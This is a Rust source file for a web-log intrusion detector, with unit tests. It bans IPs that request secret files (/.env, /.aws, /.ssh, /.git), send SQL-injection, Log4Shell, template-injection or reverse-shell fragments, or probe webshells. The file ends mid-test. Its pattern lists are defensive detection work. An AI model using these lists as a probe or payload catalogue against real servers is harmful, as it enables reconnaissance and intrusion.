use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::Mutex;
use std::time::Duration;

use chrono::{DateTime, Utc};

use ipnet::IpNet;

use crate::detector::Detector;
use crate::detectors::netkey::source_key;
use crate::detectors::payload_wave::PayloadWave;
use crate::http_path::{
    decode_query, decoded_base64_tokens, log_hex_to_percent, normalize_path_full, split_target,
    sql_canonical,
};
use crate::models::{Action, DetectionSignal, EventType, NormalizedEvent};

/// Default prefix paths (`starts_with` on the raw request target).
pub fn default_probe_paths() -> Vec<String> {
    ["/wp-login.php", "/xmlrpc.php", "/.env", "/phpmyadmin", "/wp-admin"]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Default segment patterns: matched case-insensitively anywhere in the path
/// (query excluded, also after one percent-decode), only on a segment
/// boundary — the pattern must start a path segment and be followed by the
/// end of the path or one of `/ . - _ ~`. So `/.git` catches
/// `/kontakt/.git/config` and `/.git-credentials` but not `/.github/` or
/// `/.gitignore-tips`; `/.env` catches `/app/.env.bak` but not `/.environment`.
pub fn default_segment_paths() -> Vec<String> {
    [
        "/.git",
        "/.svn",
        "/.hg",
        "/.env",
        "/.aws",
        "/.ssh",
        "/.DS_Store",
        "/.htpasswd",
        "/vendor/phpunit",
        // 2026-10-22 production review: credential files of developer and
        // AI-agent tooling, Vite dev-server file access (CVE-2025-30208).
        "/.claude",
        "/.docker",
        "/.npmrc",
        "/.netrc",
        "/.pypirc",
        "/.gitconfig",
        "/@fs/",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default query patterns: case-insensitive substrings looked for in the
/// query string and in the path. Checked on the raw text, after one and two
/// percent-decodes (`%252e%252e%252f` → `%2e%2e%2f` → `../`) and on the
/// SQL-folded form ([`sql_canonical`] of the form-decoded text: `+` = space,
/// `/**/` comments and whitespace runs = one space). Each is an exploit
/// primitive that has no business in a normal URL (pearcmd/peclcmd LFI→RCE,
/// PHP-CGI argument injection, traversal to system files, Log4Shell, SQL
/// injection, reflected XSS).
///
/// The SQL patterns are multi-word on purpose: a shop search or a library
/// catalogue gets plain words (`select`, `union`, even the title "European
/// Union select committee"), so `union select` alone is not a default — only
/// `union select` followed by a typical injection token.
pub fn default_query_patterns() -> Vec<String> {
    [
        "pearcmd",
        "peclcmd",
        "allow_url_include",
        "auto_prepend_file",
        "/etc/passwd",
        "/proc/self/environ",
        "win.ini",
        "..%2f",
        "php://filter",
        "php://input",
        "jndi:",
        // SQL injection (sqlmap and manual probes, 2026-10-22 review).
        "union all select",
        "union distinct select",
        "union select null",
        "union select 0x",
        "union select 1",
        "union select '",
        "union select \"",
        "union select (",
        "union select @@",
        "union select char(",
        "union select concat",
        "union select md5(",
        "extractvalue(",
        "updatexml(",
        "information_schema",
        "concat(0x",
        "sleep(",
        "benchmark(",
        "waitfor delay",
        "dbms_pipe.receive_message(",
        "' or '1'='1",
        "\" or \"1\"=\"1",
        "' or 1=1",
        // Reflected XSS.
        "<script",
        // 2026-11-27 review (targeted, low-volume exploitation): payload
        // classes the lists above missed — server-side template injection
        // probes, command injection / reverse shells, SSRF to cloud
        // metadata, obfuscated Log4Shell lookups, PHP code injection.
        // (Traversal inside a parameter is `detect_traversal`'s job.)
        "{{7*",
        "${7*",
        "#{7*",
        "<%= 7*",
        "__class__",
        "__globals__",
        "__subclasses__",
        "/dev/tcp/",
        "/bin/sh",
        "/bin/bash",
        "bash -i",
        "bash -c",
        "wget http",
        "curl http",
        "cmd.exe",
        "base64_decode(",
        "shell_exec(",
        "passthru(",
        "phpinfo()",
        "<?php",
        "<?=",
        "169.254.169.254",
        "metadata.google.internal",
        "100.100.100.200",
        "gopher://",
        "dict://",
        "ldap://",
        "ldaps://",
        "rmi://",
        "${::-",
        "${lower:",
        "${upper:",
        "${env:",
        "${sys:",
        // sqlmap boundary / column-count probes.
        "order by 1-- ",
        "order by 1000",
        "(select (elt(",
        "and (select ",
        "pg_sleep(",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default exact paths (path without query, trailing `/` ignored,
/// case-insensitive): reconnaissance for exposed MCP / OpenAI-compatible LLM
/// endpoints, plus root-level stack-fingerprinting / secret files. Exact
/// match only, so `/mcp-news` or `/blog/mcp` never match.
/// Deliberately **not** included: `/.well-known/mcp` and `/llms.txt`
/// (legitimate discovery files AI agents may fetch) and `/sse` (too generic).
pub fn default_exact_paths() -> Vec<String> {
    [
        "/mcp",
        "/api/mcp",
        "/v1/models",
        // 2026-11-27: stack fingerprinting and secret files that a targeted
        // (low-noise) reconnaissance asks for before choosing an exploit.
        // Root-level only and exact, so an application's own
        // `/app/package.json` or `/docs/swagger.json` is not affected.
        "/composer.json",
        "/composer.lock",
        "/package.json",
        "/package-lock.json",
        "/yarn.lock",
        "/server-status",
        "/server-info",
        "/phpinfo.php",
        "/info.php",
        "/actuator/env",
        "/actuator/heapdump",
        "/sftp-config.json",
        "/.vscode/sftp.json",
        "/docker-compose.yml",
        "/docker-compose.yaml",
        "/terraform.tfstate",
        "/wp-config.php.bak",
        "/wp-config.php~",
        "/wp-config.bak",
        "/solr/admin/info/system",
        "/_cat/indices",
        // 2026-12: control request of the ARTEX LLM attack-agent framework
        // before fuzzing (learns what a 404 looks like; FBI IC3 PSA
        // 2026-12-05). A tool fingerprint nobody requests by accident.
        "/zzz-nonexistent-xyz123",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default upload directories in which a server-side script is never a
/// legitimate request target (WordPress, Drupal, Magento media). A request
/// for `/wp-content/uploads/2026/11/x.php` is either a probe for someone
/// else's webshell or the use of a dropped one; both get a single-hit ban.
pub fn default_upload_script_dirs() -> Vec<String> {
    [
        "/wp-content/uploads/",
        "/sites/default/files/",
        "/pub/media/",
        // Magento SessionReaper-style chain: uploaded file, then a check for
        // `/media/custom_options/quote/<x>/<y>/<n>index.php`.
        "/media/custom_options/",
    ]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Script extensions checked inside `upload_script_dirs`.
const UPLOAD_SCRIPT_EXTENSIONS: &[&str] = &[
    ".php", ".php3", ".php4", ".php5", ".php7", ".php8", ".phtml", ".pht", ".phar", ".jsp",
    ".jspx", ".asp", ".aspx",
];

/// Two-level traversal inside a query parameter (`?f=../../wp-config.php`,
/// `?f=..\\..\\x`), looked for in the query only (raw and after one / two
/// percent-decodes) when traversal detection is on. A `..` in the *path* is
/// judged by whether it escapes the root instead.
const QUERY_TRAVERSAL: &[&str] = &["../../", "..\\..\\"];

/// Default **soft** reconnaissance paths (exact, like `exact_paths`):
/// stack-fingerprinting files that a real visitor or a search engine rarely
/// asks for, but a single request is no proof. Each distinct soft pattern
/// a source hits within [`DEFAULT_SOFT_WINDOW_SECS`] is a weak signal
/// (36 points); three distinct ones reach the scoring threshold (100) and
/// ban the source for [`DEFAULT_SOFT_BAN_SECS`]. This is the low-noise,
/// "look first, exploit later" reconnaissance of targeted (often
/// tool- or LLM-driven) attacks, which never trips a rate threshold.
pub fn default_soft_paths() -> Vec<String> {
    [
        // CMS version / install files
        "/readme.html",
        "/readme.txt",
        "/license.txt",
        "/changelog.txt",
        "/changelog.md",
        "/core/changelog.txt",
        "/core/install.php",
        "/core/misc/drupal.js",
        "/magento_version",
        "/administrator/manifests/files/joomla.xml",
        "/wp-includes/wlwmanifest.xml",
        // WordPress user enumeration (collection, not a single user page)
        "/wp-json/wp/v2/users",
        // API description / framework introspection
        "/swagger.json",
        "/swagger.yaml",
        "/swagger-ui.html",
        "/swagger-ui",
        "/swagger",
        "/openapi.json",
        "/openapi.yaml",
        "/api-docs",
        "/v2/api-docs",
        "/v3/api-docs",
        "/api/swagger.json",
        "/graphiql",
        "/actuator",
        "/actuator/health",
        "/actuator/info",
        "/api/v1/status",
        // web server / platform config files
        "/.htaccess",
        "/web.config",
        "/crossdomain.xml",
        "/elmah.axd",
        "/trace.axd",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default soft query patterns: case-insensitive substrings of `&` + the
/// percent-decoded query, so `&author=` anchors a parameter name
/// (`?author=1`, but not `?post_author=1`).
pub fn default_soft_query_patterns() -> Vec<String> {
    ["rest_route=/wp/v2/users", "&author=", "&xdebug_session_start=", "&phpinfo="]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Soft tier: how long a source's distinct soft hits are remembered
/// (= scoring's default accumulation window).
pub const DEFAULT_SOFT_WINDOW_SECS: u64 = 1800;
/// Ban asked for by soft signals once they add up (24 h).
pub const DEFAULT_SOFT_BAN_SECS: u64 = 86_400;
/// Severity / confidence of one soft hit: 40 × 0.9 = 36 points.
const SOFT_SEVERITY: u8 = 40;
const SOFT_CONFIDENCE: f32 = 0.9;
/// Sources tracked by the soft tier at most.
const SOFT_MAX_SOURCES: usize = 100_000;

/// Soft-tier memory: per source, (start of its window, soft pattern ids hit).
type SoftSeen = HashMap<IpNet, (DateTime<Utc>, Vec<u16>)>;

/// Referer prefixes a browser can send; a Referer outside these is set by a
/// tool and is checked for payloads.
const BROWSER_REFERER_SCHEMES: &[&str] = &["http://", "https://", "android-app://"];

pub use crate::http_path::percent_decode;

/// Default ban for a `query_patterns` hit (6 h). A single SQLi/XSS/LFI
/// token in a query string is weaker evidence than a request for a probe
/// path: search-engine crawlers follow URLs an attacker planted elsewhere
/// (`/catalogsearch/result/?q=…updatexml(…)`), and SQL injection is often
/// sent through residential proxies / mobile CGNAT whose addresses are
/// shared with real users. The ban is still immediate (sqlmap is stopped at
/// its first payload); repeat offenders are lengthened by the scoring
/// engine's recidive policy.
pub const DEFAULT_QUERY_BAN_SECS: u64 = 21_600;

/// Detects HTTP requests to suspicious/probed paths.
///
/// A single hit produces an immediate detection signal. Match kinds:
/// `paths` (prefix, case-sensitive, of the raw target **or** of the
/// normalised path — see [`crate::http_path`] — so `//xmlrpc.php` and
/// `/%78mlrpc.php` match `/xmlrpc.php`), `segment_paths` (segment anywhere
/// in the path), `query_patterns` (substring of the query or of the path,
/// raw / decoded / SQL-folded), `exact_paths`, and a path traversal that
/// climbs above the root (`/cgi-bin/.%2e/.%2e/bin/sh`).
pub struct PathProbeDetector {
    paths: Vec<String>,
    /// Lower-cased segment patterns.
    segment_paths: Vec<String>,
    /// Lower-cased query substrings.
    query_patterns: Vec<String>,
    /// `query_patterns` folded with [`sql_canonical`] (same order).
    query_patterns_folded: Vec<String>,
    /// Lower-cased exact paths without trailing `/`.
    exact_paths: Vec<String>,
    /// Lower-cased upload directories where a script request is a probe.
    upload_script_dirs: Vec<String>,
    /// Flag a `..` that escapes the document root.
    detect_traversal: bool,
    ban_duration: Duration,
    /// Ban for a `query_patterns` match (path, segment, exact and traversal
    /// matches use `ban_duration`).
    query_ban_duration: Duration,
    /// IPv6 ban prefix (128 = per address, the default here).
    ipv6_prefix: u8,
    /// Look for payloads inside base64 tokens of the query and the path.
    inspect_base64: bool,
    /// Look for payloads in a non-URL `Referer` (metadata `referer`).
    inspect_referer: bool,
    /// Lower-cased soft exact paths (no trailing `/`).
    soft_paths: Vec<String>,
    /// Lower-cased soft query substrings (matched on `&` + decoded query).
    soft_query_patterns: Vec<String>,
    soft_window: Duration,
    soft_ban_duration: Duration,
    /// Per source: (first hit of the current window, soft pattern ids seen).
    soft_seen: Mutex<SoftSeen>,
    /// Optional under-attack state fed by payload hits.
    payload_wave: Option<PayloadWave>,
}

impl PathProbeDetector {
    /// All defaults: prefix, segment, query and exact lists, traversal on;
    /// 72 h bans, 6 h for a query pattern.
    pub fn new() -> Self {
        Self::with_config(default_probe_paths(), Duration::from_secs(259200)) // 72h
            .with_extended_matching(
                default_segment_paths(),
                default_query_patterns(),
                default_exact_paths(),
            )
            .with_traversal_detection(true)
            .with_upload_script_dirs(default_upload_script_dirs())
            .with_soft_tier(
                default_soft_paths(),
                default_soft_query_patterns(),
                Duration::from_secs(DEFAULT_SOFT_WINDOW_SECS),
                Duration::from_secs(DEFAULT_SOFT_BAN_SECS),
            )
            .with_query_ban_duration(Duration::from_secs(DEFAULT_QUERY_BAN_SECS))
    }

    /// Create with custom prefix paths and ban duration (prefix matching
    /// only; add the other kinds with [`Self::with_extended_matching`] and
    /// [`Self::with_traversal_detection`]). Query-pattern matches use the
    /// same ban until [`Self::with_query_ban_duration`] sets their own.
    pub fn with_config(paths: Vec<String>, ban_duration: Duration) -> Self {
        Self {
            paths,
            segment_paths: Vec::new(),
            query_patterns: Vec::new(),
            query_patterns_folded: Vec::new(),
            exact_paths: Vec::new(),
            upload_script_dirs: Vec::new(),
            detect_traversal: false,
            ban_duration,
            query_ban_duration: ban_duration,
            ipv6_prefix: 128,
            inspect_base64: true,
            inspect_referer: true,
            soft_paths: Vec::new(),
            soft_query_patterns: Vec::new(),
            soft_window: Duration::from_secs(DEFAULT_SOFT_WINDOW_SECS),
            soft_ban_duration: Duration::from_secs(DEFAULT_SOFT_BAN_SECS),
            soft_seen: Mutex::new(HashMap::new()),
            payload_wave: None,
        }
    }

    /// Set the segment / query / exact pattern lists (empty list = off).
    pub fn with_extended_matching(
        mut self,
        segment_paths: Vec<String>,
        query_patterns: Vec<String>,
        exact_paths: Vec<String>,
    ) -> Self {
        let clean = |v: Vec<String>| -> Vec<String> {
            let mut out: Vec<String> = Vec::with_capacity(v.len());
            for p in v {
                let p = p.trim().to_lowercase();
                if !p.is_empty() && !out.contains(&p) {
                    out.push(p);
                }
            }
            out
        };
        self.segment_paths = clean(segment_paths);
        self.query_patterns = clean(query_patterns);
        self.query_patterns_folded = self
            .query_patterns
            .iter()
            .map(|p| sql_canonical(p).trim().to_string())
            .collect();
        self.exact_paths = clean(exact_paths)
            .into_iter()
            .map(|p| {
                let t = p.trim_end_matches('/');
                if t.is_empty() { "/".to_string() } else { t.to_string() }
            })
            .collect();
        self
    }

    /// Flag requests whose path climbs above the root with `..` (after one
    /// or two percent-decodes). Off for [`Self::with_config`], on for
    /// [`Self::new`] and the plugin default.
    pub fn with_traversal_detection(mut self, on: bool) -> Self {
        self.detect_traversal = on;
        self
    }

    /// Directories (matched anywhere in the normalised path,
    /// case-insensitive) in which a request for a server-side script is a
    /// probe; empty = off. See [`default_upload_script_dirs`].
    pub fn with_upload_script_dirs(mut self, dirs: Vec<String>) -> Self {
        let mut out: Vec<String> = Vec::with_capacity(dirs.len());
        for d in dirs {
            let d = d.trim().to_lowercase();
            if !d.is_empty() && !out.contains(&d) {
                out.push(d);
            }
        }
        self.upload_script_dirs = out;
        self
    }

    /// Script inside an upload directory (lower-cased normalised path).
    fn upload_script_match(&self, path_lc: &str) -> Option<&str> {
        // `x.php/extra` (PATH_INFO) executes x.php as well.
        let is_script = path_lc.split('/').any(|seg| {
            UPLOAD_SCRIPT_EXTENSIONS.iter().any(|ext| seg.ends_with(ext) && seg.len() > ext.len())
        });
        if !is_script {
            return None;
        }
        self.upload_script_dirs.iter().map(String::as_str).find(|d| {
            path_lc.find(d).is_some_and(|pos| {
                let after = &path_lc[pos + d.len()..];
                after.split('/').any(|seg| {
                    UPLOAD_SCRIPT_EXTENSIONS
                        .iter()
                        .any(|ext| seg.ends_with(ext) && seg.len() > ext.len())
                })
            })
        })
    }

    /// Ban for a `query_patterns` match (see [`DEFAULT_QUERY_BAN_SECS`]).
    pub fn with_query_ban_duration(mut self, d: Duration) -> Self {
        self.query_ban_duration = d;
        self
    }

    /// Ban IPv6 sources as this prefix (0 or 128 = per address).
    pub fn with_ipv6_prefix(mut self, prefix: u8) -> Self {
        self.ipv6_prefix = prefix;
        self
    }

    /// Decode base64 tokens of the query / path and match payload patterns
    /// on the decoded text (default on). Never flags base64 by itself.
    pub fn with_base64_inspection(mut self, on: bool) -> Self {
        self.inspect_base64 = on;
        self
    }

    /// Match payload patterns in a `Referer` that is not a browser URL
    /// (default on; needs a parser filling metadata `referer`).
    pub fn with_referer_inspection(mut self, on: bool) -> Self {
        self.inspect_referer = on;
        self
    }

    /// Soft reconnaissance tier (empty lists = off), see
    /// [`default_soft_paths`].
    pub fn with_soft_tier(
        mut self,
        paths: Vec<String>,
        query_patterns: Vec<String>,
        window: Duration,
        ban: Duration,
    ) -> Self {
        let mut sp: Vec<String> = Vec::new();
        for p in paths {
            let p = p.trim().to_lowercase();
            let t = p.trim_end_matches('/');
            let t = if t.is_empty() { "/".to_string() } else { t.to_string() };
            if !p.is_empty() && !sp.contains(&t) {
                sp.push(t);
            }
        }
        let mut sq: Vec<String> = Vec::new();
        for q in query_patterns {
            let q = q.trim().to_lowercase();
            if !q.is_empty() && !sq.contains(&q) {
                sq.push(q);
            }
        }
        self.soft_paths = sp;
        self.soft_query_patterns = sq;
        self.soft_window = window;
        self.soft_ban_duration = ban;
        self
    }

    /// Feed payload hits into an under-attack state (see
    /// [`crate::detectors::payload_wave`]).
    pub fn with_payload_wave(mut self, wave: Option<PayloadWave>) -> Self {
        self.payload_wave = wave;
        self
    }

    /// Payload patterns in a free text treated like a query string (raw,
    /// decoded once / twice, SQL-folded, traversal, base64-decoded tokens).
    /// Returns (kind, pattern).
    fn payload_match(&self, text: &str) -> Option<(&'static str, String)> {
        if text.is_empty() || (self.query_patterns.is_empty() && !self.detect_traversal) {
            return None;
        }
        let raw = text.to_lowercase();
        let once = percent_decode(&raw).to_lowercase();
        let twice = percent_decode(&once).to_lowercase();
        if self.detect_traversal {
            if let Some(t) = QUERY_TRAVERSAL
                .iter()
                .find(|t| raw.contains(**t) || once.contains(**t) || twice.contains(**t))
            {
                return Some(("query pattern", t.to_string()));
            }
        }
        let folded = sql_canonical(&decode_query(&decode_query(text)));
        if let Some(m) = self.query_pattern_match(&[&raw, &once, &twice], &[&folded]) {
            return Some(("query pattern", m));
        }
        if self.inspect_base64 {
            if let Some(m) = self.base64_payload(&percent_decode(text)) {
                return Some(("base64 payload", m));
            }
        }
        None
    }

    /// A payload inside a base64 token of `text` (case preserved).
    fn base64_payload(&self, text: &str) -> Option<String> {
        for decoded in decoded_base64_tokens(text) {
            let lc = decoded.to_lowercase();
            if self.detect_traversal {
                if let Some(t) = QUERY_TRAVERSAL.iter().find(|t| lc.contains(**t)) {
                    return Some(t.to_string());
                }
            }
            let folded = sql_canonical(&lc);
            if let Some(m) = self.query_pattern_match(&[&lc], &[&folded]) {
                return Some(m);
            }
        }
        None
    }

    /// Soft pattern id hit by `target`, if any.
    fn soft_match(&self, target: &str) -> Option<(u16, String)> {
        if self.soft_paths.is_empty() && self.soft_query_patterns.is_empty() {
            return None;
        }
        let once = normalize_path_full(target, 1);
        let lc = once.path.to_lowercase();
        let t = lc.trim_end_matches('/');
        let norm = if t.is_empty() { "/" } else { t };
        if let Some(i) = self.soft_paths.iter().position(|p| p == norm) {
            return Some((i as u16, self.soft_paths[i].clone()));
        }
        let (_, query) = split_target(target);
        if !query.is_empty() && !self.soft_query_patterns.is_empty() {
            let q = format!("&{}", decode_query(query).to_lowercase());
            if let Some(i) = self.soft_query_patterns.iter().position(|p| q.contains(p.as_str())) {
                let id = (self.soft_paths.len() + i) as u16;
                return Some((id, self.soft_query_patterns[i].clone()));
            }
        }
        None
    }

    /// Record a soft hit; `Some(distinct hits so far)` when it is new for
    /// this source in the current window.
    fn soft_record(&self, key: IpNet, id: u16, now: DateTime<Utc>) -> Option<usize> {
        let window = chrono::Duration::from_std(self.soft_window).unwrap_or(chrono::Duration::zero());
        let mut seen = self.soft_seen.lock().ok()?;
        if seen.len() >= SOFT_MAX_SOURCES && !seen.contains_key(&key) {
            seen.retain(|_, (t, _)| now - *t < window);
            if seen.len() >= SOFT_MAX_SOURCES {
                return None;
            }
        }
        let entry = seen.entry(key).or_insert_with(|| (now, Vec::new()));
        if now - entry.0 >= window {
            *entry = (now, Vec::new());
        }
        if entry.1.contains(&id) {
            return None;
        }
        entry.1.push(id);
        Some(entry.1.len())
    }

    fn compute_evidence_hash(ip: &IpAddr, path: &str) -> [u8; 32] {
        let input = format!("{ip}:path_probe:{path}");
        *blake3::hash(input.as_bytes()).as_bytes()
    }

    /// Check if the given request path matches any suspicious path.
    /// Uses starts_with to catch sub-paths like `/wp-admin/install.php`.
    fn matches_probe_path(&self, request_path: &str) -> Option<&str> {
        for probe in &self.paths {
            if request_path.starts_with(probe.as_str()) {
                return Some(probe.as_str());
            }
        }
        None
    }

    /// Segment match on a lower-cased path (see [`default_segment_paths`]).
    fn segment_match<'a>(patterns: &'a [String], path_lc: &str) -> Option<&'a str> {
        for pat in patterns {
            let mut from = 0;
            while let Some(pos) = path_lc[from..].find(pat.as_str()) {
                let start = from + pos;
                let end = start + pat.len();
                let starts_segment = pat.starts_with('/') || start == 0 || path_lc.as_bytes()[start - 1] == b'/';
                let ends_ok = pat.ends_with('/')
                    || end == path_lc.len()
                    || matches!(path_lc.as_bytes()[end], b'/' | b'.' | b'-' | b'_' | b'~');
                if starts_segment && ends_ok {
                    return Some(pat.as_str());
                }
                from = start + pat.chars().next().map_or(1, char::len_utf8);
                if from >= path_lc.len() {
                    break;
                }
            }
        }
        None
    }

    /// First query pattern found in any of the plain haystacks or (folded
    /// pattern) in any of the SQL-folded haystacks.
    fn query_pattern_match(&self, plain: &[&str], folded: &[&str]) -> Option<String> {
        for (pat, pat_folded) in self.query_patterns.iter().zip(&self.query_patterns_folded) {
            if plain.iter().any(|h| h.contains(pat.as_str()))
                || (!pat_folded.is_empty()
                    && folded.iter().any(|h| h.contains(pat_folded.as_str())))
            {
                return Some(pat.clone());
            }
        }
        None
    }

    /// Which pattern (and of which kind) matched the request target.
    fn match_target(&self, target: &str) -> Option<(&'static str, String)> {
        // nginx logs a raw `"` or `\` as `\x22` / `\x5C`.
        let target = &*log_hex_to_percent(target);
        let once = normalize_path_full(target, 1);
        if let Some(p) = self
            .matches_probe_path(target)
            .or_else(|| self.matches_probe_path(&once.path))
        {
            return Some(("path", p.to_string()));
        }
        if self.segment_paths.is_empty()
            && self.query_patterns.is_empty()
            && self.exact_paths.is_empty()
            && self.upload_script_dirs.is_empty()
            && !self.detect_traversal
        {
            return None;
        }
        let (raw_path, query) = split_target(target);
        let raw_path_lc = raw_path.to_lowercase();
        let once_lc = once.path.to_lowercase();
        // Second decode only when the first one left escapes behind.
        let twice = once
            .path
            .contains('%')
            .then(|| normalize_path_full(target, 2));
        let twice_lc = twice.as_ref().map(|t| t.path.to_lowercase());

        if !self.exact_paths.is_empty() {
            let trimmed = once_lc.trim_end_matches('/');
            let norm = if trimmed.is_empty() { "/" } else { trimmed };
            if let Some(e) = self.exact_paths.iter().find(|e| e.as_str() == norm) {
                return Some(("exact path", e.clone()));
            }
        }
        if !self.segment_paths.is_empty() {
            for hay in [Some(&once_lc), twice_lc.as_ref(), Some(&raw_path_lc)]
                .into_iter()
                .flatten()
            {
                if let Some(m) = Self::segment_match(&self.segment_paths, hay) {
                    return Some(("path segment", m.to_string()));
                }
            }
        }
        if !self.upload_script_dirs.is_empty() {
            for hay in [Some(&once_lc), twice_lc.as_ref()].into_iter().flatten() {
                if let Some(d) = self.upload_script_match(hay) {
                    return Some(("script in upload directory", d.to_string()));
                }
            }
        }
        if self.detect_traversal
            && (once.escapes_root || twice.as_ref().is_some_and(|t| t.escapes_root))
        {
            return Some(("path traversal", "..".to_string()));
        }
        if !self.query_patterns.is_empty() {
            // Path: raw, decoded once / twice (already resolved).
            let mut plain: Vec<&str> = vec![raw_path_lc.as_str(), once_lc.as_str()];
            if let Some(t) = twice_lc.as_deref() {
                plain.push(t);
            }
            let path_folded = sql_canonical(twice_lc.as_deref().unwrap_or(&once_lc));
            let mut folded: Vec<&str> = vec![path_folded.as_str()];
            // Query: raw, decoded once / twice (`+` kept, the historic
            // behaviour), and form-decoded twice then SQL-folded.
            let (q_raw, q_once, q_twice, q_folded);
            if !query.is_empty() {
                q_raw = query.to_lowercase();
                q_once = percent_decode(&q_raw).to_lowercase();
                q_twice = percent_decode(&q_once).to_lowercase();
                q_folded = sql_canonical(&decode_query(&decode_query(query)));
                if self.detect_traversal {
                    if let Some(t) = QUERY_TRAVERSAL.iter().find(|t| {
                        q_raw.contains(**t) || q_once.contains(**t) || q_twice.contains(**t)
                    }) {
                        return Some(("query pattern", t.to_string()));
                    }
                }
                plain.extend([q_raw.as_str(), q_once.as_str(), q_twice.as_str()]);
                folded.push(q_folded.as_str());
            }
            if let Some(m) = self.query_pattern_match(&plain, &folded) {
                return Some(("query pattern", m));
            }
            if self.inspect_base64 {
                let path_dec = percent_decode(raw_path);
                let query_dec = percent_decode(query);
                if let Some(m) = self
                    .base64_payload(&query_dec)
                    .or_else(|| self.base64_payload(&path_dec))
                {
                    return Some(("base64 payload", m));
                }
            }
        }
        None
    }
}

impl Default for PathProbeDetector {
    fn default() -> Self {
        Self::new()
    }
}

impl Detector for PathProbeDetector {
    fn name(&self) -> &str {
        "path_probe"
    }

    fn process(&self, event: &NormalizedEvent) -> Option<DetectionSignal> {
        // Inspect all HTTP events — a probe to a suspicious path is malicious
        // regardless of whether the server returned 200, 404, or 503.
        match event.event_type {
            EventType::HttpRequest | EventType::Http4xx | EventType::Http5xx => {}
            _ => return None,
        }
        if let Some(w) = &self.payload_wave {
            w.tick(event.timestamp);
        }

        let request_path = event.metadata.get("path")?;
        let ip = event.source_ip;
        let subject: IpNet = source_key(ip, self.ipv6_prefix);

        let hit = self.match_target(request_path).or_else(|| {
            if !self.inspect_referer {
                return None;
            }
            let r = event.metadata.get("referer")?;
            let lc = r.trim_start().to_ascii_lowercase();
            if BROWSER_REFERER_SCHEMES.iter().any(|s| lc.starts_with(s)) {
                return None;
            }
            self.payload_match(&log_hex_to_percent(r))
                .map(|(_, m)| ("referer payload", m))
        });

        let Some((kind, matched)) = hit else {
            // Soft reconnaissance tier.
            let (id, pat) = self.soft_match(request_path)?;
            let n = self.soft_record(subject, id, event.timestamp)?;
            let reason = format!(
                "Path probe: reconnaissance '{pat}' from {ip} ({n} distinct in {} min)",
                self.soft_window.as_secs() / 60
            );
            return Some(DetectionSignal {
                source_ip: subject,
                severity: SOFT_SEVERITY,
                confidence: SOFT_CONFIDENCE,
                evidence_hash: Self::compute_evidence_hash(&ip, &format!("soft:{pat}")),
                reason,
                suggested_action: Action::Ban(self.soft_ban_duration),
                detector_name: self.name().to_string(),
                timestamp: event.timestamp,
            });
        };

        let is_payload = matches!(
            kind,
            "query pattern" | "base64 payload" | "referer payload" | "path traversal"
        );
        if is_payload {
            if let Some(w) = &self.payload_wave {
                w.record(ip, event.timestamp);
            }
        }
        let reason = if kind == "path" {
            format!("Path probe: request to suspicious path '{}' from {}", matched, ip)
        } else {
            format!("Path probe: {kind} '{}' matched in request from {}", matched, ip)
        };
        let evidence_hash = Self::compute_evidence_hash(&ip, &matched);
        let ban = if matches!(kind, "query pattern" | "base64 payload" | "referer payload") {
            self.query_ban_duration
        } else {
            self.ban_duration
        };

        Some(DetectionSignal {
            source_ip: subject,
            severity: 200,
            confidence: 0.95,
            reason,
            evidence_hash,
            suggested_action: Action::Ban(ban),
            detector_name: self.name().to_string(),
            timestamp: event.timestamp,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;
    use std::collections::HashMap;

    fn make_http_event(
        ip: &str,
        path: &str,
        event_type: EventType,
    ) -> NormalizedEvent {
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), path.to_string());
        metadata.insert("method".to_string(), "GET".to_string());
        metadata.insert("user_agent".to_string(), "Mozilla/5.0".to_string());
        metadata.insert("status_code".to_string(), "404".to_string());
        NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: ip.parse().unwrap(),
            event_type,
            source_name: "nginx".to_string(),
            raw_line: format!("GET {path} HTTP/1.1"),
            metadata,
        }
    }

    #[test]
    fn wp_login_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal = det.process(&event).expect("should detect wp-login");
        assert_eq!(signal.severity, 200);
        assert_eq!(signal.confidence, 0.95);
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(259200))
        );
        assert!(signal.reason.contains("/wp-login.php"));
    }

    #[test]
    fn env_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/.env", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn xmlrpc_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/xmlrpc.php", EventType::HttpRequest);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn phpmyadmin_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/phpmyadmin", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn wp_admin_subpath_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/wp-admin/install.php", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn index_html_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/index.html", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn normal_path_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/api/v1/users", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn auth_failure_event_ignored() {
        let mut det = PathProbeDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), "/wp-login.php".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::AuthFailure,
            source_name: "ssh".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn http5xx_also_detected() {
        let mut det = PathProbeDetector::new();
